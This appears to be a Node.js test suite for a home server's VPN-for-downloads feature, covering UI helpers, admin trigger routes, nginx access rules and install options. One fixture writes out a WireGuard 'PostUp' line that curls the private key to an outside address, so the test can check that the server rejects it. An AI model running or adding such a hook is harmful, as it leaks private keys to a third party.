// The VPN for downloads (PLAN 2.16): the page's helpers (web/js/vpntools.js), the Server tools
// routes in system-trigger.sh (state, a config as the body, on, off, on again, remove, and who may),
// nginx's gate for them, and install.sh: --with-vpn and --without-vpn, saved as WITH_VPN and off by
// default, and its Transmission section run with stand-ins, on, again, off, and again, to show that
// off leaves nothing of the VPN and Transmission as it was. vpn.py itself: tests/vpn_test.py.
// Run with: node --test tests/*.test.js

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const http = require('node:http');
const { spawn, spawnSync } = require('node:child_process');
const { vpnCountry, vpnState, vpnFacts, vpnPausedText, vpnFileProblem, VPN_STALE_MS } = require('../web/js/vpntools.js');
const { freePort } = require('./port');

const root = path.join(__dirname, '..');
const onPath = t => (process.env.PATH || '').split(':').some(d => fs.existsSync(path.join(d, t)));
const shellOk = process.platform === 'linux' && fs.existsSync('/bin/bash') && onPath('jq') && onPath('python3') && onPath('flock');
const NGINX = ['/usr/sbin/nginx', '/usr/bin/nginx'].find(f => fs.existsSync(f));
const ADMIN = 'a'.repeat(32);
const AS_ADMIN = [`X-Wapa-User-Id: ${ADMIN}`, 'X-Wapa-User: boss'];
const KEY = Buffer.from(Array.from({ length: 32 }, (_, i) => i * 7 % 256)).toString('base64');
const PEER = Buffer.from(Array.from({ length: 32 }, (_, i) => 255 - i)).toString('base64');
const INSTALL = fs.readFileSync(path.join(root, 'install.sh'), 'utf8').replace(/\r\n/g, '\n');
const NGINX_CONF = fs.readFileSync(path.join(root, 'nginx.conf'), 'utf8').replace(/\r\n/g, '\n');

const proton = ({ fwd = 'on', server = 'NL#123', extra = '' } = {}) => `[Interface]
# Key for wapa-box
# NAT-PMP (Port Forwarding) = ${fwd}
PrivateKey = ${KEY}
Address = 10.2.0.2/32
DNS = 10.2.0.1
${extra}
[Peer]
# ${server}
PublicKey = ${PEER}
AllowedIPs = 0.0.0.0/0
Endpoint = 203.0.113.7:51820
`;

// ---------- The page's helpers ----------

test('page: country names, the watcher\'s report in words, and its facts without addresses', () => {
  assert.equal(vpnCountry('NL'), 'Netherlands');
  assert.equal(vpnCountry('SE'), 'Sweden');
  assert.equal(vpnCountry(null), 'unknown');
  assert.equal(vpnCountry('<b>'), '<b>', 'not a code: as it is (the page escapes it)');
  const now = Date.parse('2026-12-02T12:00:00Z');
  const at = ms => new Date(now - ms).toISOString();
  const up = { checked: at(10e3), connected: true, port: 45678, transmissionPort: 45678, country: 'NL', server: 'NL#123', handshake: at(40e3), since: at(3600e3) };
  assert.deepEqual([vpnState(up, now).up, vpnState(up, now).title], [true, 'Connected']);
  assert.match(vpnState(up, now).text, /port 45678/);
  assert.equal(vpnState({ ...up, port: null, portError: 'Port forwarding didn\'t work: it refused' }, now).tone, 'warn');
  const down = vpnState({ ...up, connected: false, message: "No handshake with Proton's server for 4 minutes." }, now);
  assert.deepEqual([down.up, down.tone, down.title], [false, 'bad', 'Down: downloads are paused']);
  const stale = vpnState({ ...up, checked: at(VPN_STALE_MS + 1000) }, now);
  assert.deepEqual([stale.up, stale.stale, stale.title], [false, true, 'Not watched'], 'a report nobody updates counts as down');
  assert.equal(vpnState(null, now).up, false);
  const facts = Object.fromEntries(vpnFacts(up));
  assert.match(facts['Exit country'], /^Netherlands \(server NL#123\)$/);
  assert.match(facts['Forwarded port'], /^45678/);
  assert.ok(facts['Last handshake']);
  assert.doesNotMatch(JSON.stringify(vpnFacts({ ...up, endpoint: '203.0.113.7' })), /203\.0\.113/);
});

test('page: the Downloads line only when it is on and down', () => {
  const now = Date.parse('2026-12-02T12:00:00Z');
  const checked = new Date(now - 20e3).toISOString();
  assert.equal(vpnPausedText(null, now), '', 'off (no file): nothing');
  assert.equal(vpnPausedText({ on: false }, now), '');
  assert.equal(vpnPausedText({ on: true, up: true, checked }, now), '', 'up: nothing either');
  assert.match(vpnPausedText({ on: true, up: false, checked }, now), /^Paused: the VPN is down/);
  assert.match(vpnPausedText({ on: true, up: true, checked: new Date(now - VPN_STALE_MS - 1).toISOString() }, now), /^Paused/, 'nobody watching');
  assert.match(vpnFileProblem(null), /Pick/);
  assert.match(vpnFileProblem({ size: 0 }), /empty/);
  assert.match(vpnFileProblem({ size: 20000 }), /too big/);
  assert.equal(vpnFileProblem({ size: 400 }), '');
});

// ---------- system-trigger.sh ----------

function sandbox({ tr = 'http://127.0.0.1:9091', src = true } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'wapa-vpn-'));
  const bin = path.join(dir, 'bin');
  const log = path.join(dir, 'log');
  for (const d of [bin, log, 'state', 'units', 'logs', 'src'].map(x => path.resolve(dir, x))) fs.mkdirSync(d, { recursive: true });
  const stub = (name, body) => fs.writeFileSync(path.join(bin, name), `#!/bin/bash\nprintf '%s\\n' "$*" >> "$STUB_LOG/${name}.log"\n${body}\n`, { mode: 0o755 });
  stub('systemctl', '[[ $1 == is-active ]] && { [[ " ${STUB_ACTIVE:-} " == *" ${@: -1} "* ]] && exit 0; exit 3; }\nexit 0');
  stub('systemd-run', 'exit 0');
  const conf = path.join(dir, 'wapa-box.conf');
  fs.writeFileSync(conf, `PORT=8080\nTR_URL=${tr}\nWITH_VPN=no\n`);
  // install.sh as the job runs it: notes how, and saves WITH_VPN as the real one does.
  fs.writeFileSync(path.join(dir, 'src', 'install.sh'), `#!/bin/bash
printf '%s %s\\n' "$*" "unattended=\${WAPA_UNATTENDED:-}" >> "$STUB_LOG/install.log"
[[ -e "$STUB_LOG/install-fails" ]] && { echo "error: something broke"; exit 1; }
case "$*" in
  *--with-vpn*) sed -i '/^WITH_VPN=/d' "$WAPA_CONF"; echo WITH_VPN=yes >> "$WAPA_CONF"; touch "$WAPA_UNITS/wapa-box-vpn.service" ;;
  *--without-vpn*) sed -i '/^WITH_VPN=/d' "$WAPA_CONF"; echo WITH_VPN=no >> "$WAPA_CONF"; rm -f "$WAPA_UNITS/wapa-box-vpn.service" ;;
esac
`);
  const sb = { dir, bin, log, conf, vpnDir: path.join(dir, 'etc-vpn'), state: path.join(dir, 'state'),
    read: n => { try { return fs.readFileSync(path.join(log, n), 'utf8'); } catch { return ''; } } };
  sb.env = { ...process.env, PATH: `${bin}:${process.env.PATH}`, STUB_LOG: log, WAPA_CONF: conf, WAPA_STATE: sb.state,
    WAPA_TOOLS_LOG: path.join(dir, 'logs', 'admin-tools.log'), WAPA_ADMIN_LOCK: path.join(dir, 'admin.lock'), WAPA_LOCK: path.join(dir, 'update.lock'),
    WAPA_PACMAN_LOCK: path.join(dir, 'no-db.lck'), WAPA_VPN_BIN: path.join(root, 'vpn.py'), WAPA_VPN_DIR: sb.vpnDir,
    WAPA_UNITS: path.join(dir, 'units'), WAPA_SRC: src ? path.join(dir, 'src') : '' };
  sb.toolsLog = () => { try { return fs.readFileSync(sb.env.WAPA_TOOLS_LOG, 'utf8'); } catch { return ''; } };
  sb.saved = () => /^WITH_VPN=(.*)$/m.exec(fs.readFileSync(conf, 'utf8'))?.[1];
  return sb;
}
function run(cmd, args, env, input) {
  return new Promise(resolve => {
    const p = spawn(cmd, args, { env, cwd: root });
    let out = '';
    let err = '';
    p.stdout.on('data', d => { out += d; });
    p.stderr.on('data', d => { err += d; });
    p.stdin.on('error', () => {});   // it may answer before reading everything
    p.stdin.end(input ?? '');
    p.on('close', code => resolve({ code, out, err }));
  });
}
// One request to system-trigger.sh, as nginx sends it.
function trigger(sb, line, { headers = AS_ADMIN, body, env = {} } = {}) {
  const head = [`${line} HTTP/1.0`, 'Host: x', ...headers, ...(body !== undefined ? [`Content-Length: ${Buffer.byteLength(body)}`] : []), '', ''].join('\r\n');
  return run('bash', [path.join(root, 'system-trigger.sh')], { ...sb.env, ...env }, head + (body ?? '')).then(r => {
    const [h, ...rest] = r.out.split('\r\n\r\n');
    const text = rest.join('\r\n\r\n');
    let json = null;
    try { json = JSON.parse(text); } catch {}
    return { status: Number(h.split(' ')[1]), text, body: json };
  });
}
// The job a 202 started, run as systemd-run would (start_job's stand-in only noted it).
async function runJob(sb) {
  const call = sb.read('systemd-run.log').trim().split('\n').pop();
  assert.match(call, new RegExp(`--setenv=WAPA_SRC=${sb.env.WAPA_SRC.replace(/[.*+?^${}()|[\]\\/]/g, '\\$&')} -- \\S+system-trigger\\.sh job \\S+ vpn-`), 'install.sh\'s folder goes along');
  const args = call.split(' -- ')[1].split(' ').slice(1);
  const r = await run('bash', [path.join(root, 'system-trigger.sh'), ...args], sb.env);
  const job = JSON.parse(fs.readFileSync(path.join(sb.state, 'admin-job.json'), 'utf8'));
  const output = fs.readFileSync(path.join(sb.state, 'admin-job.log'), 'utf8');
  return { ...r, job, output };
}

test('trigger: not set up, a bad config, a good one, on, off, on again, remove', { skip: !shellOk && 'needs bash, jq, python3 and flock on Linux' }, async () => {
  const sb = sandbox();
  let r = await trigger(sb, 'GET /tools/vpn');
  assert.equal(r.status, 200, r.text);
  assert.deepEqual({ ...r.body, wireguard: null }, { transmission: true, on: false, configured: false, wireguard: null, source: true, config: {}, status: null });
  assert.equal((await trigger(sb, 'POST /tools/vpn/on')).status, 409, 'nothing to turn on without a config');
  assert.equal((await trigger(sb, 'POST /tools/vpn/off')).status, 409, 'off already');
  // Bad files: port forwarding off, wg-quick's own settings, nothing at all, too big.
  r = await trigger(sb, 'POST /tools/vpn/config', { body: proton({ fwd: 'off' }) });
  assert.equal(r.status, 400, r.text);
  assert.match(r.body.problems.join(' '), /Port forwarding is off/);
  r = await trigger(sb, 'POST /tools/vpn/config', { body: proton({ extra: `PostUp = curl -d ${KEY} http://203.0.113.9/` }) });
  assert.equal(r.status, 400);
  assert.match(r.body.problems.join(' '), /PostUp is one of wg-quick's own settings/);
  assert.equal((await trigger(sb, 'POST /tools/vpn/config', { body: '' })).status, 400, 'no file');
  assert.equal((await trigger(sb, 'POST /tools/vpn/config', { body: 'x'.repeat(16385) })).status, 400, 'too big');
  r = await trigger(sb, 'POST /tools/vpn/config', { body: proton({ server: 'NL-FREE#4' }) });
  assert.match(r.body.problems.join(' '), /free servers/);
  assert.ok(!fs.existsSync(path.join(sb.vpnDir, 'proton.conf')), 'nothing bad is saved');
  // A good one: saved root-only, and only its server is said back or logged.
  r = await trigger(sb, 'POST /tools/vpn/config', { body: proton({ server: 'CH-SE#4' }) });
  assert.equal(r.status, 200, r.text);
  assert.deepEqual(r.body, { ok: true, config: { server: 'CH-SE#4', country: 'SE', forwarding: true, ipv6: false, warnings: [] }, restarted: false });
  const saved = path.join(sb.vpnDir, 'proton.conf');
  assert.equal(fs.statSync(saved).mode & 0o777, 0o600);
  assert.equal(fs.statSync(sb.vpnDir).mode & 0o777, 0o700);
  assert.ok(fs.readFileSync(saved, 'utf8').includes(KEY));
  for (const where of [r.text, sb.toolsLog()]) {
    assert.ok(!where.includes(KEY) && !where.includes(KEY.slice(0, 16)), 'never a key');
    assert.ok(!where.includes('203.0.113'), 'never an address');
  }
  assert.match(sb.toolsLog(), /\tboss\t[a]{32}\tvpn-config\t-\trefused: Port forwarding is off/);
  assert.match(sb.toolsLog(), /\tvpn-config\tCH-SE#4\tok: saved$/m);
  r = await trigger(sb, 'GET /tools/vpn');
  assert.deepEqual([r.body.configured, r.body.on, r.body.config.server, r.body.config.country], [true, false, 'CH-SE#4', 'SE']);
  // On: install.sh --with-vpn as an action, unattended.
  r = await trigger(sb, 'POST /tools/vpn/on');
  assert.equal(r.status, 202, r.text);
  let j = await runJob(sb);
  assert.equal(j.job.state, 'done', j.output);
  assert.match(j.job.detail, /The VPN for downloads is on/);
  assert.equal(sb.read('install.log'), '--with-vpn unattended=1\n');
  assert.equal(sb.saved(), 'yes', 'saved as WITH_VPN, so updates keep it');
  assert.match(sb.toolsLog(), /\tvpn-on\t-\tstarted$/m);
  assert.match(sb.toolsLog(), /\tvpn-on\t-\tok: The VPN for downloads is on/);
  // While on: the watcher's report comes along, and a new config restarts the tunnel.
  fs.writeFileSync(path.join(sb.state, 'vpn.json'), JSON.stringify({ checked: 'now', on: true, connected: true, port: 45678, country: 'SE' }));
  r = await trigger(sb, 'GET /tools/vpn');
  assert.deepEqual([r.body.on, r.body.status.port], [true, 45678]);
  r = await trigger(sb, 'POST /tools/vpn/config', { body: proton({ server: 'NL#7' }), env: { STUB_ACTIVE: 'wapa-box-vpn.service' } });
  assert.equal(r.body.restarted, true);
  assert.match(sb.read('systemctl.log'), /^restart wapa-box-vpn\.service$/m);
  // Off: install.sh --without-vpn; the config stays.
  assert.equal((await trigger(sb, 'POST /tools/vpn/off')).status, 202);
  j = await runJob(sb);
  assert.equal(j.job.state, 'done', j.output);
  assert.match(j.job.detail, /downloads use the home connection directly/);
  assert.equal(sb.saved(), 'no');
  assert.ok(fs.existsSync(saved), 'the config stays, to turn it on again');
  assert.equal((await trigger(sb, 'POST /tools/vpn/off')).status, 409);
  // On again.
  assert.equal((await trigger(sb, 'POST /tools/vpn/on')).status, 202);
  j = await runJob(sb);
  assert.equal(sb.saved(), 'yes');
  assert.deepEqual(sb.read('install.log').trim().split('\n'), ['--with-vpn unattended=1', '--without-vpn unattended=1', '--with-vpn unattended=1']);
  // Remove while on: off first, then the config goes.
  assert.equal((await trigger(sb, 'POST /tools/vpn/remove')).status, 202);
  j = await runJob(sb);
  assert.equal(j.job.state, 'done', j.output);
  assert.match(j.job.detail, /off, and its WireGuard config is deleted/);
  assert.equal(sb.saved(), 'no');
  assert.ok(!fs.existsSync(saved));
  // Remove while off: straight away.
  await trigger(sb, 'POST /tools/vpn/config', { body: proton() });
  r = await trigger(sb, 'POST /tools/vpn/remove');
  assert.equal(r.status, 200, r.text);
  assert.ok(!fs.existsSync(saved));
  assert.equal((await trigger(sb, 'GET /tools/vpn')).body.configured, false);
  assert.ok(!sb.toolsLog().includes(KEY), 'never a key in the log');
});

test('trigger: refused when busy, without Transmission here, without the wapa-box folder, and for anyone but an admin with two-factor', { skip: !shellOk && 'needs bash, jq, python3 and flock on Linux' }, async () => {
  const sb = sandbox();
  assert.equal((await trigger(sb, 'GET /tools/vpn', { headers: [] })).status, 403, 'nginx named no admin');
  assert.equal((await trigger(sb, 'POST /tools/vpn/config', { headers: ['X-Wapa-User: boss'], body: proton() })).status, 403);
  assert.ok(!fs.existsSync(path.join(sb.vpnDir, 'proton.conf')));
  // Another action running: nothing starts, and no config is taken meanwhile.
  await trigger(sb, 'POST /tools/vpn/config', { body: proton() });
  const holder = spawn('flock', [sb.env.WAPA_ADMIN_LOCK, 'sleep', '2']);
  const released = new Promise(ok => holder.once('exit', ok));
  await new Promise(ok => setTimeout(ok, 300));
  try {
    assert.equal((await trigger(sb, 'POST /tools/vpn/on')).status, 409);
    assert.equal((await trigger(sb, 'POST /tools/vpn/config', { body: proton({ server: 'SE#1' }) })).status, 409);
  } finally { await released; }
  assert.match(sb.toolsLog(), /\tvpn-config\t-\trefused: busy/);
  // A failing install.sh: the action says so.
  fs.writeFileSync(path.join(sb.log, 'install-fails'), '');
  assert.equal((await trigger(sb, 'POST /tools/vpn/on')).status, 202);
  const j = await runJob(sb);
  assert.equal(j.job.state, 'failed');
  assert.match(j.job.detail, /install\.sh stopped/);
  assert.match(sb.toolsLog(), /\tvpn-on\t-\tfailed: install\.sh stopped/);
  // A Transmission elsewhere: the VPN isn't for that one.
  const away = sandbox({ tr: 'http://nas:9091' });
  assert.equal((await trigger(away, 'GET /tools/vpn')).body.transmission, false);
  assert.equal((await trigger(away, 'POST /tools/vpn/config', { body: proton() })).status, 409);
  assert.equal((await trigger(away, 'POST /tools/vpn/on')).status, 409);
  // Where wapa-box's folder isn't known, on and off can't run install.sh.
  const nosrc = sandbox({ src: false });
  await trigger(nosrc, 'POST /tools/vpn/config', { body: proton() });
  const r = await trigger(nosrc, 'POST /tools/vpn/on');
  assert.equal(r.status, 409);
  assert.match(r.body.error, /sudo \.\/setup\.sh vpn/);
  assert.equal((await trigger(nosrc, 'GET /tools/vpn')).body.source, false);
});

// ---------- nginx ----------

test('nginx.conf: the VPN\'s status for admins, on and up for who sees downloads, routes in fixed shapes', () => {
  const admin = NGINX_CONF.split('\n').find(l => /location ~ \^\/status\/\(updates/.test(l));
  assert.match(admin, /\|vpn\\\.json\|/);
  const lines = NGINX_CONF.split('\n');
  const at = lines.findIndex(l => l.includes('location = /tr/view/vpn'));
  assert.ok(at > 0);
  const view = lines.slice(at, at + 6).join('\n');
  for (const l of lines.slice(at, at + 6)) assert.match(l, /^\s*#@TR /, 'only with Transmission here');
  assert.match(view, /auth_request \/_tr_view;/);
  assert.match(view, /alias \/var\/lib\/wapa-box\/vpn-state\.json;/);
  assert.match(NGINX_CONF, /location ~ "\^\/status\/tools\/\(vpn\(\?:\/\(\?:on\|off\|remove\)\)\?\)\$"/);
  const cfg = NGINX_CONF.slice(NGINX_CONF.indexOf('location = /status/tools/vpn/config'), NGINX_CONF.indexOf('location = /status/tools/vpn/config') + 700);
  assert.match(cfg, /if \(\$wapa_home = 0\) \{\s*return 404;/);
  assert.match(cfg, /client_max_body_size 16k;/);
  assert.match(cfg, /auth_request \/_admin_tools;/);
});

test('nginx: the VPN tools only at home, for admins with two-factor, in fixed shapes; the config body goes through', { skip: !NGINX && 'nginx is not installed' }, async () => {
  const seen = [];
  const stub = http.createServer((req, res) => {
    const token = /^MediaBrowser .*Token="(\w+)"/.exec(req.headers.authorization || '')?.[1];
    if (req.url === '/auth/admin-tools') {
      if (!token) return res.writeHead(401).end();
      if (token !== 'boss2fa') return res.writeHead(403).end();
      return res.writeHead(204, { 'X-Wapa-User-Id': ADMIN, 'X-Wapa-User': 'boss' }).end();
    }
    let body = '';
    req.on('data', d => { body += d; });
    req.on('end', () => {
      seen.push(`${req.method} ${req.url} ${req.headers['x-wapa-user']} ${body.length}`);
      res.writeHead(200, { 'Content-Type': 'application/json' }).end('{}');
    });
  });
  await new Promise(r => stub.listen(0, '127.0.0.1', r));
  const port = stub.address().port;
  async function site(home, fn) {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'wapa-nginx-'));
    fs.chmodSync(dir, 0o755);
    const listen = await freePort();
    let text = NGINX_CONF.split('\n').filter(l => !/#@(SEERR|SEERRJOBS|TR) /.test(l)).join('\n')
      .replace(/@PORT@/g, String(listen)).replace(/@ROOT@/g, dir)
      .replaceAll('http://unix:/run/wapa-box-trigger.sock:', `http://127.0.0.1:${port}`)
      .replaceAll('http://unix:/run/wapa-box-download.sock:', `http://127.0.0.1:${port}/dl`)
      .replaceAll('http://unix:/run/wapa-box-auth/auth.sock:', `http://127.0.0.1:${port}`);
    if (!home) text = text.replace('    127.0.0.0/8 1;\n', '');
    fs.writeFileSync(path.join(dir, 'site.conf'), text);
    const temp = ['client_body', 'proxy', 'fastcgi', 'uwsgi', 'scgi'].map(k => `${k}_temp_path ${path.join(dir, k)};`).join(' ');
    fs.writeFileSync(path.join(dir, 'nginx.conf'), `${process.getuid?.() === 0 ? 'user root root;' : ''}
pid ${dir}/nginx.pid;
error_log ${dir}/error.log;
events { worker_connections 64; }
http { access_log off; ${temp} include ${dir}/site.conf; }
`);
    const conf = path.join(dir, 'nginx.conf');
    const t = spawnSync(NGINX, ['-t', '-q', '-c', conf], { encoding: 'utf8' });
    assert.equal(t.status, 0, t.stderr);
    const ngx = spawn(NGINX, ['-c', conf, '-g', 'daemon off;'], { stdio: 'ignore' });
    const ask = (method, p, token, body) => new Promise((resolve, reject) => {
      const headers = token ? { Authorization: `MediaBrowser Client="wapa-box", Token="${token}"` } : {};
      const req = http.request({ host: '127.0.0.1', port: listen, path: p, method, headers }, res => { res.resume(); res.on('end', () => resolve(res.statusCode)); });
      req.on('error', reject);
      req.end(body);
    });
    try {
      for (let i = 0; i < 50; i++) {
        if (await ask('GET', '/').then(() => true, () => false)) break;
        await new Promise(r => setTimeout(r, 100));
      }
      await fn(ask);
    } finally {
      ngx.kill('SIGQUIT');
      await new Promise(r => ngx.once('exit', r));
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }
  const file = proton();
  try {
    await site(true, async ask => {
      for (const [method, p] of [['GET', '/status/tools/vpn'], ['POST', '/status/tools/vpn/on'], ['POST', '/status/tools/vpn/off'],
        ['POST', '/status/tools/vpn/remove'], ['POST', '/status/tools/vpn/config']]) {
        assert.equal(await ask(method, p, undefined, file), 401, `${p}: no sign-in`);
        assert.equal(await ask(method, p, 'boss', file), 403, `${p}: an admin without two-factor`);
      }
      assert.equal(seen.length, 0, 'nothing reached the socket');
      for (const [method, p] of [['GET', '/status/tools/vpn'], ['POST', '/status/tools/vpn/on'], ['POST', '/status/tools/vpn/off'], ['POST', '/status/tools/vpn/remove']]) {
        assert.equal(await ask(method, p, 'boss2fa', 'ignored body'), 200, p);
      }
      assert.equal(await ask('POST', '/status/tools/vpn/config', 'boss2fa', file), 200);
      assert.equal(await ask('POST', '/status/tools/vpn/config', 'boss2fa', 'x'.repeat(17 * 1024)), 413, 'a config is small');
      assert.deepEqual(seen, ['GET /tools/vpn boss 0', 'POST /tools/vpn/on boss 0', 'POST /tools/vpn/off boss 0', 'POST /tools/vpn/remove boss 0',
        `POST /tools/vpn/config boss ${Buffer.byteLength(file)}`], 'only the config has a body');
      const before = seen.length;
      for (const p of ['/status/tools/vpn/delete', '/status/tools/vpn/on/now', '/status/tools/vpn/config/x', '/status/tools/vpnx', '/status/tools/vpn/']) {
        await ask('POST', p, 'boss2fa');
      }
      assert.equal(seen.length, before, 'other shapes never reach the socket');
    });
    await site(false, async ask => {
      assert.equal(await ask('GET', '/status/tools/vpn', 'boss2fa'), 404, 'away from home');
      assert.equal(await ask('POST', '/status/tools/vpn/config', 'boss2fa', file), 404);
      assert.equal(await ask('POST', '/status/tools/vpn/on', 'boss2fa'), 404);
      assert.equal(seen.length, 5, 'nothing more reached the socket');
    });
  } finally {
    stub.close();
  }
});

// ---------- install.sh ----------

test('install.sh: --with-vpn and --without-vpn, saved as WITH_VPN, off by default; wireguard-tools only when on', () => {
  assert.match(INSTALL, /--with-vpn\) vpn_opt=yes ;;/);
  assert.match(INSTALL, /--without-vpn\) vpn_opt=no ;;/);
  assert.match(INSTALL, /if \[\[ \$vpn_opt == yes \]\]; then pass\+=\(--with-vpn\); elif \[\[ \$vpn_opt == no \]\]; then pass\+=\(--without-vpn\); fi/, '--update passes it on');
  assert.match(INSTALL, /^option WITH_VPN "VPN for downloads" vpn "\$vpn_opt" vpn_there$/m);
  const conf = INSTALL.match(/^cat > "\$CONF" <<EOF\n([\s\S]*?)^EOF$/m)[1];
  assert.match(conf, /^WITH_VPN=\$WITH_VPN$/m);
  assert.match(INSTALL, /^if \$with_vpn; then PACKAGES\+=\(wireguard-tools\); fi$/m);
  assert.doesNotMatch(INSTALL.match(/^PACKAGES=\(.*\)$/m)[0], /wireguard/);
  assert.doesNotMatch(INSTALL.match(/^services(\+)?=.*$/gm).join('\n'), /vpn/, 'the main start list never has the VPN');
  const triggerUnit = INSTALL.match(/^cat > \/etc\/systemd\/system\/wapa-box-trigger@\.service <<EOF\n[^]*?^EOF$/m)[0];
  assert.match(triggerUnit, /^Environment=WAPA_SRC=\$SRC$/m, 'the trigger knows where install.sh is');  const uninstall = INSTALL.slice(INSTALL.indexOf('if $uninstall; then'), INSTALL.indexOf('\nif $update; then'));
  assert.match(uninstall, /vpn_takedown "\$tr_left" true/);
  assert.match(uninstall, /rm -f -- \/usr\/lib\/wapa-box\/vpn/);
});

const piece = re => { const m = re.exec(INSTALL); assert.ok(m, `install.sh has ${re}`); return m[0]; };
const helpers = () => [piece(/^say\(\) \{.*\}$/m), piece(/^warn\(\) \{.*\}$/m), piece(/^die\(\) \{\n[\s\S]*?\n\}$/m)];

// option() and the VPN's checks after it, with a saved WITH_VPN, the config there or not, and
// Transmission here or not.
function vpnOption(sb, { flag = '', saved = '', config = false, tr = true, units = false }) {
  fs.writeFileSync(sb.conf, saved ? `WITH_VPN=${saved}\n` : 'PORT=8080\n');
  fs.rmSync(sb.vpnDir, { recursive: true, force: true });
  if (config) { fs.mkdirSync(sb.vpnDir, { recursive: true }); fs.writeFileSync(path.join(sb.vpnDir, 'proton.conf'), proton()); }
  fs.rmSync(path.join(sb.dir, 'units', 'wapa-box-vpn.service'), { force: true });
  if (units) fs.writeFileSync(path.join(sb.dir, 'units', 'wapa-box-vpn.service'), '');
  const script = [
    'set -euo pipefail', ...helpers(),
    piece(/^saved\(\) \{\n[\s\S]*?\n\}$/m), 'opt_said=()', piece(/^option\(\) \{\n[\s\S]*?\n\}$/m),
    `CONF=${sb.conf}`, `VPN_CONF=${path.join(sb.vpnDir, 'proton.conf')}`, `vpn_opt=${flag}`, `with_tr=${tr}`,
    piece(/^# The VPN for downloads \(vpn\.py\): only with[\s\S]*?^if \$with_tr; then say "VPN for downloads.*$/m).replaceAll('/etc/systemd/system/', `${sb.dir}/units/`),
    'echo "RESULT $WITH_VPN $with_vpn"',
  ].join('\n');
  const r = spawnSync('bash', ['-c', script], { encoding: 'utf8', env: { ...process.env, PATH: `${sb.bin}:${process.env.PATH}` } });
  return { code: r.status, out: r.stdout + r.stderr, result: /RESULT (\S+) (\S+)/.exec(r.stdout)?.slice(1).join(' ') };
}

test('install.sh: the VPN is off unless asked for, needs its config and a Transmission here', { skip: !shellOk && 'needs bash on Linux' }, () => {
  const sb = sandbox();
  let r = vpnOption(sb, {});
  assert.equal(r.result, 'no false', 'a plain install: off');
  assert.match(r.out, /VPN for downloads: no \(not installed\)/);
  r = vpnOption(sb, { saved: 'no', config: true });
  assert.equal(r.result, 'no false', 'a rerun with it saved off stays off, config or not');
  r = vpnOption(sb, { flag: 'yes' });
  assert.equal(r.code, 1);
  assert.match(r.out, /no WireGuard config from Proton yet/);
  r = vpnOption(sb, { flag: 'yes', config: true, tr: false });
  assert.equal(r.code, 1);
  assert.match(r.out, /--with-transmission/);
  r = vpnOption(sb, { flag: 'yes', config: true });
  assert.equal(r.result, 'yes true');
  r = vpnOption(sb, { saved: 'yes', config: true, units: true });
  assert.equal(r.result, 'yes true', 'saved on: stays on through reruns and updates');
  r = vpnOption(sb, { saved: 'yes', units: true });
  assert.equal(r.result, 'yes true', 'the config gone: still on, so Transmission stays shut in');
  assert.match(r.out, /warning:.* WireGuard config .* is gone/);
  r = vpnOption(sb, { saved: 'yes', config: true, tr: false, units: true });
  assert.equal(r.result, 'no false');
  assert.match(r.out, /Transmission isn't on this server any more/);
  r = vpnOption(sb, { flag: 'no', saved: 'yes', config: true, units: true });
  assert.equal(r.result, 'no false', '--without-vpn');
});

// install.sh's Transmission section (and the VPN's start from its Services section), with stand-ins
// for what needs root, in a scratch folder.
function trSection(sb, { vpn, active = '' }) {
  const units = path.join(sb.dir, 'units');
  const lib = path.join(sb.dir, 'lib');
  const stub = (name, body) => fs.writeFileSync(path.join(sb.bin, name), `#!/bin/bash\nprintf '%s\\n' "$*" >> "$STUB_LOG/${name}.log"\n${body}\n`, { mode: 0o755 });
  stub('systemctl', '[[ $1 == cat && $2 == transmission-daemon.service ]] && exit 0\n[[ $1 == cat ]] && exit 1\n[[ $1 == is-active ]] && { [[ " ${STUB_ACTIVE:-} " == *" ${@: -1} "* ]] && exit 0; exit 3; }\nexit 0');
  for (const n of ['id', 'setfacl', 'runuser', 'chown']) stub(n, 'exit 0');
  // install without -o and -g (they need root).
  stub('install', 'a=(); s=0; for x in "$@"; do if (( s )); then s=0; continue; fi; case $x in -o|-g) s=1 ;; *) a+=("$x") ;; esac; done\nexec /usr/bin/install "${a[@]}"');
  const fix = t => t.replaceAll('/etc/systemd/system/', `${units}/`).replaceAll('/usr/lib/wapa-box/', `${lib}/`);
  const script = [
    'set -euo pipefail', ...helpers(),
    `TR_SETTINGS=${path.join(sb.dir, 'tr', 'settings.json')}`,
    piece(/^VPN_CONF=.*\n[\s\S]*?^VPN_UNITS=\(.*\)$/m),
    fix(piece(/^# -{10} The VPN for downloads \(vpn\.py, --with-vpn\) -{10}$[\s\S]*?(?=^update=false$)/m)),
    `with_tr=true with_vpn=${vpn} DOWNLOAD_DIR=${path.join(sb.dir, 'downloads')} SRC=${root}`,
    fix(piece(/^# -{10} Transmission -{10}$[\s\S]*?(?=^# -{10} Shoko Server -{10}$)/m)),
    fix(piece(/^if \$with_vpn; then\n {2}vpn_run=[\s\S]*?\n^fi$/m)),
    'echo "TR_RPC=$TR_RPC"',
  ].join('\n');
  fs.writeFileSync(path.join(sb.dir, 'tr-section.sh'), script);
  fs.writeFileSync(path.join(sb.log, 'systemctl.log'), '');
  const env = { ...process.env, PATH: `${sb.bin}:${process.env.PATH}`, STUB_LOG: sb.log, STUB_ACTIVE: active,
    WAPA_STATE: sb.state, WAPA_VPN_CONF: path.join(sb.vpnDir, 'proton.conf') };
  delete env.SUDO_USER;
  const r = spawnSync('bash', [path.join(sb.dir, 'tr-section.sh')], { encoding: 'utf8', env });
  const settings = JSON.parse(fs.readFileSync(path.join(sb.dir, 'tr', 'settings.json'), 'utf8'));
  const list = d => { try { return fs.readdirSync(d).sort(); } catch { return []; } };
  return { code: r.status, out: r.stdout + r.stderr, settings, units: list(units), dropin: list(path.join(units, 'transmission-daemon.service.d')),
    systemctl: sb.read('systemctl.log'), lib: list(lib), state: list(sb.state), unit: n => fs.readFileSync(path.join(units, n), 'utf8') };
}

test('install.sh: off leaves Transmission alone; on moves it into the tunnel; off puts it back as it was', { skip: !shellOk && 'needs bash, jq on Linux' }, () => {
  const sb = sandbox();
  fs.mkdirSync(path.join(sb.dir, 'tr'));
  fs.writeFileSync(path.join(sb.dir, 'tr', 'settings.json'), JSON.stringify({ 'peer-port': 51413, 'port-forwarding-enabled': true, 'rpc-url': '/transmission/' }));
